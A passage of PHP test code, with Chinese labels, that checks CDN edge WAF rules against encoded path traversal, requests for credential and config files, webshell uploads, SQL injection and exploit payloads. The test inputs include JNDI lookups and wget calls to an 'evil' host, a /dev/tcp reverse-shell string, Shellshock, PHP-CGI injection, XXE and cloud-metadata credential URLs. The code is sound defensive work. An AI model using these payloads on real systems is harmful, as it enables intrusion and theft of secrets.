			|| preg_match($re, '203.0.113.10/path') !== 0) {
			$cdnClientIpOk = false;
		}
	}
	ext_check('CDN 边缘校验 X-Client-IP 与 Client-IP 地址列表污染（缺头放行）', $cdnClientIpOk);
	$cdnPaths = isset($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'])
		? $edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'] : '';
	$cdnPathsRe = $cdnPaths !== '' ? '~' . $cdnPaths . '~i' : '';
	ext_check('CDN 边缘路径规则扩展拦截部署配置暴露与双编码/Overlong 穿越',
		$cdnPathsRe !== ''
		&& strpos($cdnPaths, '%252f') !== false
		&& strpos($cdnPaths, '%c0%ae') !== false
		&& strpos($cdnPaths, 'actuator') !== false
		&& strpos($cdnPaths, 'htaccess') !== false
		&& preg_match($cdnPathsRe, '/.git/config') === 1
		&& preg_match($cdnPathsRe, '/.env') === 1
		&& preg_match($cdnPathsRe, '/..%2fadmin') === 1
		&& preg_match($cdnPathsRe, '/%c0%ae%c0%ae/') === 1
		&& preg_match($cdnPathsRe, '/composer.json') === 1
		&& preg_match($cdnPathsRe, '/actuator/env') === 1
		&& preg_match($cdnPathsRe, '/index.php') === 0);
ext_check('CDN 边缘路径扩展拦截 DB/SSH/Web 服务器配置与 Actuator 高危端点',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/my.cnf') === 1
	&& preg_match($cdnPathsRe, '/redis.conf') === 1
	&& preg_match($cdnPathsRe, '/sshd_config') === 1
	&& preg_match($cdnPathsRe, '/apache2.conf') === 1
	&& preg_match($cdnPathsRe, '/pg_hba.conf') === 1
	&& preg_match($cdnPathsRe, '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php') === 1
	&& preg_match($cdnPathsRe, '/usr/local/lib/php/pearcmd.php') === 1
	&& preg_match($cdnPathsRe, '/usr/local/lib/php/peclcmd.php') === 1
	&& preg_match($cdnPathsRe, '/actuator/gateway/routes') === 1
	&& preg_match($cdnPathsRe, '/actuator/shutdown') === 1
	&& preg_match($cdnPathsRe, '/actuator/logfile') === 1
	&& preg_match($cdnPathsRe, '/nginx_status') === 1
	&& preg_match($cdnPathsRe, '/fpm-status') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截备份后缀/压缩数据库导出与整站归档',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/db.dump') === 1
	&& preg_match($cdnPathsRe, '/db.dump.zip') === 1
	&& preg_match($cdnPathsRe, '/dump.sql.tar.gz') === 1
	&& preg_match($cdnPathsRe, '/backup.zip') === 1
	&& preg_match($cdnPathsRe, '/www.tar.gz') === 1
	&& preg_match($cdnPathsRe, '/index.php~') === 1
	&& preg_match($cdnPathsRe, '/normal/archive.zip') === 0);
ext_check('CDN 边缘路径扩展拦截 Laravel Ignition/Debugbar 与 Clockwork 调试端点',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/_ignition/execute-solution') === 1
	&& preg_match($cdnPathsRe, '/_debugbar/open') === 1
	&& preg_match($cdnPathsRe, '/__clockwork/app') === 1
	&& preg_match($cdnPathsRe, '/normal/page') === 0);
ext_check('CDN 边缘路径规则扩展拦截依赖清单/CI 配置/phpinfo 与 CRLF 编码',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, 'phpinfo') !== false
	&& preg_match($cdnPathsRe, '/.gitignore') === 1
	&& preg_match($cdnPathsRe, '/requirements.txt') === 1
	&& preg_match($cdnPathsRe, '/phpunit.xml') === 1
	&& preg_match($cdnPathsRe, '/.github/workflows/ci.yml') === 1
	&& preg_match($cdnPathsRe, '/phpinfo.php') === 1
	&& preg_match($cdnPathsRe, '/a%0d%0aSet-Cookie:x') === 1
	&& preg_match($cdnPathsRe, '/CVS/Entries') === 1
	&& preg_match($cdnPathsRe, '/.bzr/branch/format') === 1
	&& preg_match($cdnPathsRe, '/%c1%9c') === 1
	&& preg_match($cdnPathsRe, '/%e0%80%af') === 1
	&& preg_match($cdnPathsRe, '/robots.txt') === 0);
ext_check('CDN 边缘路径扩展拦截 SSH 密钥/凭据/CI 配置/Overlong 斜杠',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/id_ed25519') === 1
	&& preg_match($cdnPathsRe, '/.git-credentials') === 1
	&& preg_match($cdnPathsRe, '/Jenkinsfile') === 1
	&& preg_match($cdnPathsRe, '/Dockerfile.dev') === 1
	&& preg_match($cdnPathsRe, '/pnpm-lock.yaml') === 1
	&& preg_match($cdnPathsRe, '/%c0%af') === 1
	&& preg_match($cdnPathsRe, '/%ef%bc%8f') === 1
	&& preg_match($cdnPathsRe, '/%e2%88%95') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截 IIS Unicode 分隔符编码',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%u002f') !== false
	&& strpos($cdnPaths, '%u005c') !== false
	&& strpos($cdnPaths, '%u2215') !== false
	&& strpos($cdnPaths, '%u2044') !== false
	&& preg_match($cdnPathsRe, '/%u002f') === 1
	&& preg_match($cdnPathsRe, '/%u005c') === 1
	&& preg_match($cdnPathsRe, '/%u2215') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截 Unicode 点变体/全角反斜杠与字面反斜杠',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%e3%80%82') !== false
	&& strpos($cdnPaths, '%ef%bd%a1') !== false
	&& strpos($cdnPaths, '%e2%80%a4') !== false
	&& strpos($cdnPaths, '%ef%b9%92') !== false
	&& strpos($cdnPaths, '%ef%bc%bc') !== false
	&& strpos($cdnPaths, '\\x5c') !== false
	&& preg_match($cdnPathsRe, '/%e3%80%82') === 1
	&& preg_match($cdnPathsRe, '/%ef%bc%bc') === 1
	&& preg_match($cdnPathsRe, '/..\\admin') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截多点点斜杠绕过',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/....//etc/passwd') === 1
	&& preg_match($cdnPathsRe, '/.../admin') === 1
	&& preg_match($cdnPathsRe, '/...\\admin') === 1
	&& preg_match($cdnPathsRe, '/file...name') === 0
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截 Overlong NUL 与分段双重编码分隔符',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%c0%80') !== false
	&& strpos($cdnPaths, '%e0%80%80') !== false
	&& strpos($cdnPaths, '%25%32%65') !== false
	&& strpos($cdnPaths, '%25%32%66') !== false
	&& strpos($cdnPaths, '%25%35%63') !== false
	&& preg_match($cdnPathsRe, '/a%c0%80b') === 1
	&& preg_match($cdnPathsRe, '/..%25%32%66etc') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截三重编码分隔符',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%2525(?:2e|2f|5c)') !== false
	&& preg_match($cdnPathsRe, '/..%25252fetc') === 1
	&& preg_match($cdnPathsRe, '/..%25255cetc') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径规则拦截 Overlong 斜杠变体',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%c0%2f') !== false
	&& strpos($cdnPaths, '%c1%1c') !== false
	&& preg_match($cdnPathsRe, '/%c0%2f') === 1
	&& preg_match($cdnPathsRe, '/%c1%1c') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 .kube/config 与 .docker/config.json 凭据暴露',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '.kube/config') !== false
	&& strpos($cdnPaths, '.docker/config\\.json') !== false
	&& preg_match($cdnPathsRe, '/.kube/config') === 1
	&& preg_match($cdnPathsRe, '/.docker/config.json') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 WEB-INF/META-INF 目录',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/WEB-INF/web.xml') === 1
	&& preg_match($cdnPathsRe, '/META-INF/context.xml') === 1
	&& preg_match($cdnPathsRe, '/WEB-INF/classes/app.class') === 1
	&& preg_match($cdnPathsRe, '/normal/web.xml') === 0);
ext_check('CDN 边缘路径拦截 Terraform 状态文件与 .terraform 目录',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '.terraform') !== false
	&& strpos($cdnPaths, 'terraform\\.tfstate') !== false
	&& preg_match($cdnPathsRe, '/.terraform/terraform.tfstate') === 1
	&& preg_match($cdnPathsRe, '/terraform.tfstate') === 1
	&& preg_match($cdnPathsRe, '/terraform.tfstate.backup') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 error_log/php_errorlog/debug.log 日志文件',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/error_log') === 1
	&& preg_match($cdnPathsRe, '/php_errorlog') === 1
	&& preg_match($cdnPathsRe, '/debug.log') === 1
	&& preg_match($cdnPathsRe, '/normal/log') === 0);
ext_check('CDN 边缘路径拦截 php.ini/nginx.conf/httpd.conf 服务配置',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/php.ini') === 1
	&& preg_match($cdnPathsRe, '/nginx.conf') === 1
	&& preg_match($cdnPathsRe, '/httpd.conf') === 1
	&& preg_match($cdnPathsRe, '/normal/app.conf') === 0);
ext_check('CDN 边缘路径拦截 access.log/error.log 访问日志',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/access.log') === 1
	&& preg_match($cdnPathsRe, '/error.log') === 1
	&& preg_match($cdnPathsRe, '/normal/file.log') === 0);
ext_check('CDN 边缘路径拦截控制字符编码/Overlong 点号与新增凭据/日志暴露',
	$cdnPathsRe !== ''
	&& strpos($cdnPaths, '%09') !== false
	&& preg_match($cdnPathsRe, '/a%09b') === 1
	&& preg_match($cdnPathsRe, '/..%0b/admin') === 1
	&& preg_match($cdnPathsRe, '/..%0c/admin') === 1
	&& preg_match($cdnPathsRe, '/%c0%2e%c0%2e/') === 1
	&& preg_match($cdnPathsRe, '/.aws/config') === 1
	&& preg_match($cdnPathsRe, '/.gnupg/secring.gpg') === 1
	&& preg_match($cdnPathsRe, '/.azure/accessTokens.json') === 1
	&& preg_match($cdnPathsRe, '/.config/gcloud/credentials.db') === 1
	&& preg_match($cdnPathsRe, '/storage/logs/laravel.log') === 1
	&& preg_match($cdnPathsRe, '/php_errors.log') === 1
	&& preg_match($cdnPathsRe, '/normal/app.log') === 0
	&& strpos($cdnPaths, '%u0000') !== false
	&& preg_match($cdnPathsRe, '/a%u0000b') === 1
	&& strpos($cdnPaths, '%f0%80%80%ae') !== false
	&& strpos($cdnPaths, '%f0%80%80%af') !== false
	&& preg_match($cdnPathsRe, '/%f0%80%80%ae%f0%80%80%ae/') === 1
	&& preg_match($cdnPathsRe, '/%f0%80%80%af') === 1
	&& preg_match($cdnPathsRe, '/.config/gh/hosts.yml') === 1
	&& preg_match($cdnPathsRe, '/.config/gcloud/credentials.db') === 1
	&& preg_match($cdnPathsRe, '/normal/config.json') === 0
	&& strpos($cdnPaths, '%u2216') !== false
	&& strpos($cdnPaths, '%u29f8') !== false
	&& strpos($cdnPaths, '%u29f9') !== false
	&& strpos($cdnPaths, '%e2%81%84') !== false
	&& preg_match($cdnPathsRe, '/%u2216') === 1
	&& preg_match($cdnPathsRe, '/%u29f8') === 1
	&& preg_match($cdnPathsRe, '/%u29f9') === 1
	&& preg_match($cdnPathsRe, '/%e2%81%84') === 1);
ext_check('CDN 边缘路径拦截 SQLite/DB/SQL 数据库文件下载',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/data/app.db') === 1
	&& preg_match($cdnPathsRe, '/db.sqlite') === 1
	&& preg_match($cdnPathsRe, '/db.sqlite3') === 1
	&& preg_match($cdnPathsRe, '/dump.sql') === 1
	&& preg_match($cdnPathsRe, '/normal/file.db.txt') === 0
	&& preg_match($cdnPathsRe, '/index.php') === 0);
ext_check('CDN 边缘路径拦截 wp-config/configuration.php 与框架日志目录',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/wp-config.php') === 1
	&& preg_match($cdnPathsRe, '/configuration.php') === 1
	&& preg_match($cdnPathsRe, '/storage/logs/app-2026.txt') === 1
	&& preg_match($cdnPathsRe, '/runtime/log/app.txt') === 1
	&& preg_match($cdnPathsRe, '/normal/settings.php') === 0);
ext_check('CDN 边缘路径拦截多类 shell/数据库历史文件',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/.zsh_history') === 1
	&& preg_match($cdnPathsRe, '/.python_history') === 1
	&& preg_match($cdnPathsRe, '/.mysql_history') === 1
	&& preg_match($cdnPathsRe, '/.psql_history') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 web.config/composer/wp-config 配置备份文件',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/web.config.bak') === 1
	&& preg_match($cdnPathsRe, '/composer.json.bak') === 1
	&& preg_match($cdnPathsRe, '/wp-config.php.bak') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 Django settings.py/local_settings.py',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/settings.py') === 1
	&& preg_match($cdnPathsRe, '/local_settings.py') === 1
	&& preg_match($cdnPathsRe, '/normal/settings.json') === 0);
ext_check('CDN 边缘路径拦截 .gitconfig 与 known_hosts',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/.gitconfig') === 1
	&& preg_match($cdnPathsRe, '/known_hosts') === 1
	&& preg_match($cdnPathsRe, '/normal/file.txt') === 0);
ext_check('CDN 边缘路径拦截 .bashrc/.zshrc/.profile/.vimrc 与四字节 Overlong ASCII 点/斜杠',
	$cdnPathsRe !== ''
	&& preg_match($cdnPathsRe, '/.bashrc') === 1
	&& preg_match($cdnPathsRe, '/.zshrc') === 1
	&& preg_match($cdnPathsRe, '/.profile') === 1
	&& preg_match($cdnPathsRe, '/.vimrc') === 1
	&& strpos($cdnPaths, '%f0%80%80%2e') !== false
	&& strpos($cdnPaths, '%f0%80%80%2f') !== false
	&& preg_match($cdnPathsRe, '/%f0%80%80%2e%f0%80%80%2e/') === 1
	&& preg_match($cdnPathsRe, '/%f0%80%80%2f') === 1
	&& preg_match($cdnPathsRe, '/normal/profile.txt') === 0);
	$cdnUpload = isset($edgeChains['secpreset_cdn_upload_v1']) ? $edgeChains['secpreset_cdn_upload_v1'] : null;
	$cdnUploadFile = is_array($cdnUpload) && isset($cdnUpload['models']['mark_post_file']['filename'])
		? strval($cdnUpload['models']['mark_post_file']['filename']) : '';
	$cdnUploadRe = $cdnUploadFile !== '' ? '~' . $cdnUploadFile . '~i' : '';
	ext_check('CDN 边缘拦截危险脚本/执行配置上传',
		is_array($cdnUpload) && $cdnUpload['table'] === '!sec_cdn_edge'
		&& $cdnUpload['arr']['action'] === 'deny'
		&& intval($cdnUpload['models']['mark_post_file']['icase']) === 1
		&& $cdnUploadRe !== ''
		&& preg_match($cdnUploadRe, 'shell.php') === 1
		&& preg_match($cdnUploadRe, 'shell.php.jpg') === 1
		&& preg_match($cdnUploadRe, '.htaccess') === 1
		&& preg_match($cdnUploadRe, '.user.ini') === 1
		&& preg_match($cdnUploadRe, 'normal.jpg') === 0);
ext_check('CDN 边缘上传规则扩展拦截 pht/phps/jspf/war/shtml/cer 与 php.ini',
	$cdnUploadRe !== ''
	&& preg_match($cdnUploadRe, 'shell.pht') === 1
	&& preg_match($cdnUploadRe, 'shell.phps') === 1
	&& preg_match($cdnUploadRe, 'shell.jspf') === 1
	&& preg_match($cdnUploadRe, 'shell.war') === 1
	&& preg_match($cdnUploadRe, 'shell.shtml') === 1
	&& preg_match($cdnUploadRe, 'shell.cer') === 1
	&& preg_match($cdnUploadRe, 'shell.cfm') === 1
	&& preg_match($cdnUploadRe, 'shell.cfc') === 1
	&& preg_match($cdnUploadRe, 'shell.ashx') === 1
	&& preg_match($cdnUploadRe, 'shell.asmx') === 1
	&& preg_match($cdnUploadRe, 'shell.jspa') === 1
	&& preg_match($cdnUploadRe, 'shell.jsw') === 1
	&& preg_match($cdnUploadRe, 'shell.jsv') === 1
	&& preg_match($cdnUploadRe, 'shell.svc') === 1
	&& preg_match($cdnUploadRe, 'shell.axd') === 1
	&& preg_match($cdnUploadRe, 'php.ini') === 1
	&& preg_match($cdnUploadRe, '.vimrc') === 1
	&& preg_match($cdnUploadRe, '.env') === 1
	&& preg_match($cdnUploadRe, '.env.local') === 1);
ext_check('CDN 边缘上传拦截 web.config 尾点/ADS 变体',
	$cdnUploadRe !== ''
	&& preg_match($cdnUploadRe, 'web.config.') === 1
	&& preg_match($cdnUploadRe, 'web.config::$DATA') === 1
	&& preg_match($cdnUploadRe, 'upload/web.config.bak') === 1
	&& preg_match($cdnUploadRe, 'normal.jpg') === 0);
	$cdnReqNoCache = isset($edgeChains['secpreset_cdn_req_cookie_nocache_v1']) ? $edgeChains['secpreset_cdn_req_cookie_nocache_v1'] : null;
	ext_check('CDN 边缘携带 Cookie 的动态请求绕过共享缓存',
		is_array($cdnReqNoCache) && $cdnReqNoCache['table'] === '!sec_cdn_edge'
		&& $cdnReqNoCache['arr']['action'] === 'continue'
		&& isset($cdnReqNoCache['models']['acl_header'], $cdnReqNoCache['models']['acl_file_ext'], $cdnReqNoCache['models']['mark_flag'])
		&& $cdnReqNoCache['models']['acl_header']['header'] === 'Cookie'
		&& intval($cdnReqNoCache['models']['acl_header']['regex']) === 1
		&& intval($cdnReqNoCache['models']['acl_file_ext']['revers']) === 1
		&& strpos($cdnReqNoCache['models']['acl_file_ext']['v'], 'css|js') !== false
		&& intval($cdnReqNoCache['models']['mark_flag']['no_cache']) === 1
		&& intval($cdnReqNoCache['models']['mark_flag']['no_disk_cache']) === 1);
	$cdnReqAuth = isset($edgeChains['secpreset_cdn_req_auth_nocache_v1']) ? $edgeChains['secpreset_cdn_req_auth_nocache_v1'] : null;
	ext_check('CDN 边缘携带 Authorization 的动态请求绕过共享缓存',
		is_array($cdnReqAuth) && $cdnReqAuth['table'] === '!sec_cdn_edge'
		&& $cdnReqAuth['arr']['action'] === 'continue'
		&& isset($cdnReqAuth['models']['acl_header'], $cdnReqAuth['models']['acl_file_ext'], $cdnReqAuth['models']['mark_flag'])
		&& $cdnReqAuth['models']['acl_header']['header'] === 'Authorization'
		&& intval($cdnReqAuth['models']['acl_header']['regex']) === 1
		&& intval($cdnReqAuth['models']['acl_file_ext']['revers']) === 1
		&& strpos($cdnReqAuth['models']['acl_file_ext']['v'], 'css|js') !== false
		&& intval($cdnReqAuth['models']['mark_flag']['no_cache']) === 1
		&& intval($cdnReqAuth['models']['mark_flag']['no_disk_cache']) === 1);
	ext_check('CDN 动态缓存绕过静态白名单覆盖现代媒体字体',
		is_array($cdnReqAuth) && isset($cdnReqAuth['models']['acl_file_ext']['v'])
		&& strpos($cdnReqAuth['models']['acl_file_ext']['v'], 'avif') !== false
		&& strpos($cdnReqAuth['models']['acl_file_ext']['v'], 'webm') !== false
		&& strpos($cdnReqAuth['models']['acl_file_ext']['v'], 'mp4') !== false
		&& strpos($cdnReqAuth['models']['acl_file_ext']['v'], 'otf') !== false);
	$cdnExploitParam = isset($edgeChains['secpreset_cdn_exploit_param_v1']) ? $edgeChains['secpreset_cdn_exploit_param_v1'] : null;
	$cdnExploitPath = isset($edgeChains['secpreset_cdn_exploit_path_v1']) ? $edgeChains['secpreset_cdn_exploit_path_v1'] : null;
	$cdnExploitCookie = isset($edgeChains['secpreset_cdn_exploit_cookie_v1']) ? $edgeChains['secpreset_cdn_exploit_cookie_v1'] : null;
	$cdnExploitReferer = isset($edgeChains['secpreset_cdn_exploit_referer_v1']) ? $edgeChains['secpreset_cdn_exploit_referer_v1'] : null;
	$cdnExploitUa = isset($edgeChains['secpreset_cdn_exploit_ua_v1']) ? $edgeChains['secpreset_cdn_exploit_ua_v1'] : null;
	$cdnExploitVal = is_array($cdnExploitParam) && isset($cdnExploitParam['models']['mark_param']['value'])
		? strval($cdnExploitParam['models']['mark_param']['value']) : '';
	$cdnExploitRe = $cdnExploitVal !== '' ? '~' . $cdnExploitVal . '~i' : '';
	ext_check('CDN 边缘拦截 JNDI/封装器/命令注入等漏洞利用载荷（参数/路径/头）',
		is_array($cdnExploitParam) && $cdnExploitParam['table'] === '!sec_cdn_edge'
		&& $cdnExploitParam['arr']['action'] === 'deny'
		&& isset($cdnExploitParam['models']['mark_param'])
		&& intval($cdnExploitParam['models']['mark_param']['get']) === 1
		&& intval($cdnExploitParam['models']['mark_param']['post']) === 1
		&& is_array($cdnExploitPath) && $cdnExploitPath['table'] === '!sec_cdn_edge'
		&& isset($cdnExploitPath['models']['acl_reg_path'])
		&& $cdnExploitPath['models']['acl_reg_path']['path'] === $cdnExploitVal
		&& is_array($cdnExploitCookie) && $cdnExploitCookie['models']['acl_header']['header'] === 'Cookie'
		&& is_array($cdnExploitReferer) && $cdnExploitReferer['models']['acl_header']['header'] === 'Referer'
		&& is_array($cdnExploitUa) && $cdnExploitUa['models']['acl_header']['header'] === 'User-Agent'
		&& $cdnExploitRe !== ''
		&& strpos($cdnExploitVal, 'jndi') !== false
		&& strpos($cdnExploitVal, 'php://') !== false
		&& preg_match($cdnExploitRe, '${jndi:ldap://evil/a}') === 1
		&& preg_match($cdnExploitRe, 'php://filter/resource=x') === 1
		&& preg_match($cdnExploitRe, ';wget http://evil/a') === 1
		&& preg_match($cdnExploitRe, 'normal-value') === 0);
	ext_check('CDN 边缘拦截 PHP-CGI 查询串参数注入且不误伤普通参数',
		$cdnExploitRe !== ''
		&& preg_match($cdnExploitRe, '?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input') === 1
		&& preg_match($cdnExploitRe, '%ADd+auto_prepend_file=php://input') === 1
		&& preg_match($cdnExploitRe, 'auto_append_file=php://input') === 1
		&& preg_match($cdnExploitRe, 'auto_prepend_file') === 0
		&& preg_match($cdnExploitRe, 'normal-value') === 0);
	$cdnExploitName = isset($edgeChains['secpreset_cdn_exploit_name_v1']) ? $edgeChains['secpreset_cdn_exploit_name_v1'] : null;
	$cdnExploitXff = isset($edgeChains['secpreset_cdn_exploit_xff_v1']) ? $edgeChains['secpreset_cdn_exploit_xff_v1'] : null;
	ext_check('CDN 边缘漏洞利用扫描扩展参数名与 X-Forwarded-For 头',
		is_array($cdnExploitName) && $cdnExploitName['table'] === '!sec_cdn_edge'
		&& $cdnExploitName['arr']['action'] === 'deny'
		&& isset($cdnExploitName['models']['acl_reg_param'])
		&& $cdnExploitName['models']['acl_reg_param']['param'] === $cdnExploitVal
		&& intval($cdnExploitName['models']['acl_reg_param']['nc']) === 1
		&& is_array($cdnExploitXff) && $cdnExploitXff['table'] === '!sec_cdn_edge'
		&& $cdnExploitXff['arr']['action'] === 'deny'
		&& isset($cdnExploitXff['models']['acl_header'])
		&& $cdnExploitXff['models']['acl_header']['header'] === 'X-Forwarded-For'
		&& intval($cdnExploitXff['models']['acl_header']['regex']) === 1
		&& intval($cdnExploitXff['models']['acl_header']['nc']) === 1
		&& $cdnExploitXff['models']['acl_header']['val'] === $cdnExploitVal);
	$cdnSqlParam = isset($edgeChains['secpreset_cdn_sql_param_v1']) ? $edgeChains['secpreset_cdn_sql_param_v1'] : null;
	$cdnSqlName = isset($edgeChains['secpreset_cdn_sql_name_v1']) ? $edgeChains['secpreset_cdn_sql_name_v1'] : null;
	$cdnSqlPath = isset($edgeChains['secpreset_cdn_sql_path_v1']) ? $edgeChains['secpreset_cdn_sql_path_v1'] : null;
	$cdnSqlCookie = isset($edgeChains['secpreset_cdn_sql_cookie_v1']) ? $edgeChains['secpreset_cdn_sql_cookie_v1'] : null;
	$cdnSqlReferer = isset($edgeChains['secpreset_cdn_sql_referer_v1']) ? $edgeChains['secpreset_cdn_sql_referer_v1'] : null;
	$cdnSqlUa = isset($edgeChains['secpreset_cdn_sql_ua_v1']) ? $edgeChains['secpreset_cdn_sql_ua_v1'] : null;
	$cdnSqlXff = isset($edgeChains['secpreset_cdn_sql_xff_v1']) ? $edgeChains['secpreset_cdn_sql_xff_v1'] : null;
	$cdnSqlVal = is_array($cdnSqlParam) && isset($cdnSqlParam['models']['mark_param']['value'])
		? strval($cdnSqlParam['models']['mark_param']['value']) : '';
	$cdnSqlRe = $cdnSqlVal !== '' ? '~' . $cdnSqlVal . '~i' : '';
	ext_check('CDN 边缘新增 SQL 注入扫描链覆盖参数值/参数名/路径与请求头',
		is_array($cdnSqlParam) && $cdnSqlParam['table'] === '!sec_cdn_edge'
		&& $cdnSqlParam['arr']['action'] === 'deny'
		&& intval($cdnSqlParam['models']['mark_param']['get']) === 1
		&& intval($cdnSqlParam['models']['mark_param']['post']) === 1
		&& is_array($cdnSqlName) && $cdnSqlName['table'] === '!sec_cdn_edge'
		&& $cdnSqlName['models']['acl_reg_param']['param'] === $cdnSqlVal
		&& intval($cdnSqlName['models']['acl_reg_param']['nc']) === 1
		&& is_array($cdnSqlPath) && $cdnSqlPath['models']['acl_reg_path']['path'] === $cdnSqlVal
		&& is_array($cdnSqlCookie) && $cdnSqlCookie['models']['acl_header']['header'] === 'Cookie'
		&& is_array($cdnSqlReferer) && $cdnSqlReferer['models']['acl_header']['header'] === 'Referer'
		&& is_array($cdnSqlUa) && $cdnSqlUa['models']['acl_header']['header'] === 'User-Agent'
		&& is_array($cdnSqlXff) && $cdnSqlXff['models']['acl_header']['header'] === 'X-Forwarded-For'
		&& $cdnSqlRe !== ''
		&& preg_match($cdnSqlRe, '1 union select 1,2,3') === 1
		&& preg_match($cdnSqlRe, '1 and sleep(5)') === 1
		&& preg_match($cdnSqlRe, 'information_schema.tables') === 1
		&& preg_match($cdnSqlRe, 'normal-value') === 0);
	ext_check('CDN 边缘 SQL 扫描同步覆盖 floor/exp/GTID 与 pg_terminate_backend',
		$cdnSqlRe !== ''
		&& preg_match($cdnSqlRe, '1 and floor(rand(0)*2)=1') === 1
		&& preg_match($cdnSqlRe, 'exp(~(select version()))') === 1
		&& preg_match($cdnSqlRe, 'GTID_SUBSET(@@version,1)') === 1
		&& preg_match($cdnSqlRe, 'select pg_terminate_backend(123)') === 1
		&& preg_match($cdnSqlRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步扩展 Spring4Shell/Struts2/Shellshock/云元数据',
	$cdnExploitRe !== ''
	&& strpos($cdnExploitVal, 'class\.module\.classLoader') !== false
	&& strpos($cdnExploitVal, '169\.254\.169\.254') !== false
	&& preg_match($cdnExploitRe, 'class.module.classLoader.URLs[0]=x') === 1
	&& preg_match($cdnExploitRe, '%{#a=@java.lang.Runtime@getRuntime()}') === 1
	&& preg_match($cdnExploitRe, '() { :; }; /bin/bash -c id') === 1
	&& preg_match($cdnExploitRe, 'http://100.100.100.200/latest/meta-data') === 1
	&& preg_match($cdnExploitRe, '/WEB-INF/web.xml') === 1);
ext_check('CDN 漏洞利用规则同步覆盖 XXE/反序列化/SSTI/本地文件协议',
	$cdnExploitRe !== ''
	&& strpos($cdnExploitVal, 'ENTITY[[:space:]]') !== false
	&& strpos($cdnExploitVal, 'rO0AB') !== false
	&& strpos($cdnExploitVal, '__class__') !== false
	&& strpos($cdnExploitVal, 'file:///(?:etc|proc|var|home|root|www)') !== false
	&& preg_match($cdnExploitRe, '<!ENTITY xxe SYSTEM \"file:///etc/passwd\">') === 1
	&& preg_match($cdnExploitRe, 'O:8:\"stdClass\":1:{s:1:\"a\";}') === 1
	&& preg_match($cdnExploitRe, '\\${7*7}') === 1
	&& preg_match($cdnExploitRe, '{{config.__class__.__init__}}') === 1
	&& preg_match($cdnExploitRe, 'hello world') === 0);
ext_check('CDN 漏洞利用规则同步覆盖直接命令/反向连接/编码管道/云元数据与敏感文件',
	$cdnExploitRe !== ''
	&& strpos($cdnExploitVal, 'base64[[:space:]]+') !== false
	&& strpos($cdnExploitVal, '/dev/(?:tcp|udp)/') !== false
	&& strpos($cdnExploitVal, '169\.254\.170\.2') !== false
	&& strpos($cdnExploitVal, 'proc/self/(?:environ|cmdline|fd|maps|root|status)') !== false
	&& preg_match($cdnExploitRe, '/a;id') === 1
	&& preg_match($cdnExploitRe, 'bash -c /dev/tcp/1.2.3.4/80') === 1
	&& preg_match($cdnExploitRe, 'base64 -d | sh') === 1
	&& preg_match($cdnExploitRe, 'http://169.254.170.2/v2/credentials') === 1
	&& preg_match($cdnExploitRe, '/proc/self/maps') === 1
	&& preg_match($cdnExploitRe, 'C:/boot.ini') === 1);
ext_check('CDN 漏洞利用规则同步覆盖 CRLF 响应拆分与 NoSQL where/function 注入',
	$cdnExploitRe !== ''
	&& strpos($cdnExploitVal, '%0d%0a') !== false
	&& strpos($cdnExploitVal, '$where') !== false
	&& strpos($cdnExploitVal, '$function') !== false
	&& preg_match($cdnExploitRe, 'foo%0d%0aSet-Cookie:x') === 1
	&& preg_match($cdnExploitRe, '{"$where":"1"}') === 1
	&& preg_match($cdnExploitRe, '{"$function":"x"}') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 SpEL/OGNL 表达式与 gopher/dict SSRF',
	$cdnExploitRe !== ''
	&& strpos($cdnExploitVal, 'java\\.lang\\.') !== false
	&& strpos($cdnExploitVal, '@java\\.lang\\.') !== false
	&& strpos($cdnExploitVal, 'gopher|dict') !== false
